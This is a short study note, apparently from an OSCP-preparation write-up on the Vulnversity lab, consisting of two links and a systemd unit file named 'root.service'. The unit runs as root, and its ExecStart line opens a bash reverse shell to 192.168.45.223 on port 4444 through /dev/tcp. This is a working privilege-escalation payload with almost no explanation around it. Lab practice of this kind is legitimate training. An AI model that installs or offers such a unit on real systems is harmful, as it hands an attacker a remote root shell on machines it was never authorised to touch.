
[https://alvinsmith.gitbook.io/progressive-oscp/untitled/vulnversity-privilege-escalation](https://alvinsmith.gitbook.io/progressive-oscp/untitled/vulnversity-privilege-escalation)

https://gist.github.com/A1vinSmith/78786df7899a840ec43c5ddecb6a4740
### Prepare your payload `root.service`

[](https://gist.github.com/A1vinSmith/78786df7899a840ec43c5ddecb6a4740#0-prepare-your-payload-rootservice)

```
[Unit]
Description=roooooooooot

[Service]
Type=simple
User=root
ExecStart=/bin/bash -c 'bash -i >& /dev/tcp/192.168.45.223/4444 0>&1'

[Install]
WantedBy=multi-user.target
```
